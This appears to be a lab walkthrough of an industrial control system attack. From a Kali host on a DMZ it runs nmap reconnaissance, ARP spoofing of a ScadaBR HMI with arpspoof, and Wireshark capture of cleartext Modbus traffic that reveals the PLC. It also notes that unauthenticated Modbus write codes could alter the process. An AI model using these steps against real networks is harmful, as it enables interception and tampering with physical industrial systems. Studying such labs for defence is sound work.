# 02 - Attack Walkthrough

**Starting point:** I already have a foothold on the DMZ (Kali at `192.168.90.113`).
**Goal:** find the PLC and read live control traffic without touching the PLC directly.

## Step 1 - Reconnaissance

```bash
ip a                          # confirm my interface and IP -> 192.168.90.113 (eth1)
sudo nmap 192.168.90.0/24     # sweep the DMZ
```

The scan found the hosts I could reach on the DMZ:

| IP | Host |
| --- | --- |
| `192.168.90.5` | ScadaBR HMI |
| `192.168.90.100` | pfSense firewall |
| `192.168.90.113` | Kali (me) |

The PLC is not here. It lives on the OT network behind pfSense, so I cannot scan it
directly from the DMZ. The way to find it is to watch the HMI talk to it.

## Step 2 - Adversary-in-the-Middle (ARP spoofing)

```bash
sudo arpspoof 192.168.90.5
```

This tells the HMI that my MAC address owns the address it was talking to, so the
HMI reroutes its traffic through my Kali box. I am now relaying its packets and
copying them on the way through. MITRE ATT&CK for ICS calls this Adversary-in-the-
Middle (T0830).

## Step 3 - Capture and read the Modbus traffic

```
Open Wireshark on eth1
Display filter:  tcp.port == 502 or modbus
```

What the capture showed:

- **Source:** `192.168.90.5` (HMI)
- **Destination:** `192.168.95.2` (PLC)  <- the PLC address, revealed
- **Protocol:** Modbus TCP, port 502
- **Function code 1, Read Coils:** bit 40 = 0, meaning the plant is running
- **Function code 4, Read Input Registers:** live process values, all in clear text

## Result

The ARP spoof worked. I intercepted every HMI-to-PLC packet, the Modbus data was
fully readable, and the PLC's address on the protected network was handed to me even
though it never appeared in my DMZ scan. From this same seat, Modbus write function
codes (5, 6, 15, 16) would let me change the process, since they need no
authentication either. I stopped at reading.
